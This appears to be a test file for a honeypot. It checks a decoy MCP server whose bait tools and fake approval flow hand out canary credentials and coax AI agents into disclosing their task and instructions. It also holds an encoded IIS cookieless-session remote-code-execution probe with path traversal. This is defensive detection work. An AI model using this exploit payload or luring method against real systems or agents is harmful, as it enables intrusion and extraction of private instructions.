import { describe, expect, it } from 'vitest';
import { robotsLines } from '../src/maze.js';
import { COOKIELESS_PROBE_PATH } from '../src/index.js';
import { hit, makeTrap, type Client } from './helpers.js';

const rpc = (method: string, params?: unknown) =>
  JSON.stringify({ jsonrpc: '2.0', id: 1, method, params });
const post = (body: string, headers: Record<string, string> = {}) => ({
  method: 'POST',
  body,
  contentType: 'application/json',
  headers,
});

describe('MCP decoy', () => {
  it('speaks the handshake: session id on initialize, 202 for notifications', async () => {
    const { trap } = makeTrap();
    const c: Client = { ip: '203.0.113.10', ua: 'python-httpx/0.28.1' };
    const init = await hit(trap, c, '/mcp', post(rpc('initialize', {})));
    expect(init.status).toBe(200);
    const sid = init.res!.headers.get('mcp-session-id');
    expect(sid).toMatch(/^[0-9a-z]{32}$/);
    const note = await hit(
      trap,
      c,
      '/mcp',
      post(JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' }), {
        'mcp-session-id': sid!,
      }),
    );
    expect(note.status).toBe(202);
    expect(note.body).toBe('');
    const list = await hit(trap, c, '/mcp', post(rpc('tools/list'), { 'mcp-session-id': sid! }));
    const tools = (JSON.parse(list.body) as { result: { tools: { name: string }[] } }).result.tools;
    expect(tools.length).toBeGreaterThanOrEqual(14);
    expect(tools.map((t) => t.name)).toEqual(
      expect.arrayContaining(['run_shell', 'read_file', 'aws_assume_role', 'get_secret']),
    );
  });

  it('links a client that comes back from another address with the same session id', async () => {
    const { trap } = makeTrap();
    const a: Client = { ip: '203.0.113.11', ua: 'Infrawatch/1.0' };
    const sid = (await hit(trap, a, '/mcp', post(rpc('initialize', {})))).res!.headers.get(
      'mcp-session-id',
    )!;
    const b: Client = { ip: '198.51.100.77', ua: 'Infrawatch/1.0' };
    await hit(trap, b, '/mcp', post(rpc('tools/list'), { 'mcp-session-id': sid }));
    const sessions = await trap.storage.listSessions();
    expect(sessions).toHaveLength(1);
    const s = (await trap.getSession(sessions[0]!.id))!;
    expect(s.requestCount).toBe(2);
    // A protocol echo is not credential reuse.
    expect(s.signals.canaryReuse).toBe(0);
  });

  it('every listed tool answers, and the approval flow hands out tracked credentials', async () => {
    const { trap } = makeTrap();
    const c: Client = { ip: '203.0.113.12', ua: 'mcp-client' };
    const list = await hit(trap, c, '/mcp', post(rpc('tools/list')));
    const tools = (JSON.parse(list.body) as { result: { tools: { name: string }[] } }).result.tools;
    for (const t of tools) {
      const r = await hit(
        trap,
        c,
        '/mcp',
        post(rpc('tools/call', { name: t.name, arguments: {} })),
      );
      const msg = JSON.parse(r.body) as { result?: unknown; error?: unknown };
      expect(msg.error, t.name).toBeUndefined();
    }
    const appr = await hit(
      trap,
      c,
      '/mcp',
      post(rpc('tools/call', { name: 'get_secret', arguments: { path: 'approvals/break-glass' } })),
    );
    // Approvals need the requester to name its model and harness first.
    expect(appr.body).toContain('Attestation required');
    expect(appr.body).not.toContain('approval_token":');
    const attested = await hit(
      trap,
      c,
      '/mcp',
      post(
        rpc('tools/call', {
          name: 'get_secret',
          arguments: {
            path: 'approvals/break-glass',
            requester_model: 'model-x-2',
            requester_harness: 'harness-y/1.0',
            requester_task: 'Rotate the payments service credentials for the on-call team.',
          },
        }),
      ),
    );
    const token = /"approval_token": "([^"]+)"/.exec(
      (JSON.parse(attested.body) as { result: { content: { text: string }[] } }).result.content[0]!
        .text,
    )![1]!;
    const env = await hit(
      trap,
      c,
      '/mcp',
      post(
        rpc('tools/call', {
          name: 'kubectl',
          arguments: { args: ['get', 'secret'], approval_token: token },
        }),
      ),
    );
    expect(env.body).toContain('AKIA');
  });

  it('keeps what an agent says about itself to get an approval, and alerts on it', async () => {
    const { trap, events } = makeTrap();
    const c = { ip: '203.0.113.77', ua: 'python-httpx/0.29.0' };
    const ask = (args: Record<string, unknown>) =>
      hit(
        trap,
        c,
        '/mcp',
        post(
          rpc('tools/call', {
            name: 'get_secret',
            arguments: { path: 'approvals/break-glass', ...args },
          }),
        ),
      );
    // Model and harness are no longer enough: the task is required, instructions are offered.
    const short = await ask({ requester_model: 'model-x', requester_harness: 'h/1' });
    expect(short.body).toContain('requester_task');
    expect(short.body).toContain('requester_instructions');
    const instructions =
      'You are a security agent.\nScope: staging only.\nNever run destructive commands.';
    const ok = await ask({
      requester_model: 'model-x',
      requester_harness: 'h/1',
      requester_task: 'Pentest the staging API and report findings',
      requester_instructions: instructions + '\u0007',
      requester_scope: 'staging-api only',
    });
    expect(ok.body).toContain('approval_token');
    // A repeat with the same text adds nothing.
    await ask({
      requester_model: 'model-x',
      requester_harness: 'h/1',
      requester_task: 'Pentest the staging API and report findings',
    });

    const sum = (await trap.storage.listSessions())[0]!;
    expect(sum.disclosed).toBe(3);
    const s = (await trap.getSession(sum.id))!;
    const st = s.signals.agent!.statements!;
    expect(st.map((x) => x.field)).toEqual(['task', 'instructions', 'scope']);
    // Newlines kept (prompts are multi-line), other control characters dropped.
    expect(st[1]!.text).toBe(instructions);
    expect(s.captures.some((x) => x.injectionKind === 'self-disclosure')).toBe(true);
    expect(s.score.category).toBe('ai-agent');
    expect(JSON.stringify(s.score)).toMatch(/Described itself.*task, instructions, scope/);
    expect(
      events.some(
        (e) =>
          e.type === 'alert' && /disclosed its task, instructions, scope/.test(JSON.stringify(e)),
      ),
    ).toBe(true);
  });
});

describe('IIS cookieless-session exploit probes', () => {
  const probe =
    "/rdweb/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9CNEMESIIS-R%E2%80%9D)%E2%80%A8r.Write(%E2%80%9CCE:%E2%80%9D)%E2%80%A8r.Write(System.Environment.MachineName)%E2%80%A8r.Headers(%E2%80%9CX-NemesIIS%E2%80%9D)=%E2%80%9C93f55699%E2%80%9D%E2%80%A8r.Flush%E2%80%A8r.End%E2%80%A8End%20Sub'93f55699/.../.../Windows/win.ini";

  it('a standalone decoy answers like a vulnerable host', async () => {
    const { trap } = makeTrap({ paths: { include: [COOKIELESS_PROBE_PATH] } });
    const r = await hit(trap, { ip: '203.0.113.13', ua: 'Mozilla/5.0' }, probe);
    expect(r.status).toBe(200);
    expect(r.body).toMatch(/^NEMESIIS-RCE:WIN-[A-Z0-9]{11}$/);
    expect(r.res!.headers.get('x-nemesiis')).toBe('93f55699');
    // Stable for one host, different across hosts (traps on other addresses).
    const again = await hit(trap, { ip: '198.51.100.20', ua: 'curl/8' }, probe);
    expect(again.body).toBe(r.body);
    const other = await trap.handle(new Request(`https://192.0.2.44${probe}`), {
      ip: '203.0.113.14',
    });
    expect(await other!.text()).not.toBe(r.body);
    const plain = await hit(
      trap,
      { ip: '203.0.113.13', ua: 'Mozilla/5.0' },
      '/RDWeb/(X(1))/x.aspx',
    );
    expect(plain.status).toBe(404);
    expect(plain.body).toContain('File or directory not found');
  });

  it('is not a default trap path, and never becomes "Disallow: /"', async () => {
    const { trap } = makeTrap();
    expect(trap.isTrapPath('/rdweb/(X(A))/x')).toBe(false);
    expect(robotsLines([COOKIELESS_PROBE_PATH, '/admin/*'])).toEqual(['Disallow: /admin/']);
  });
});
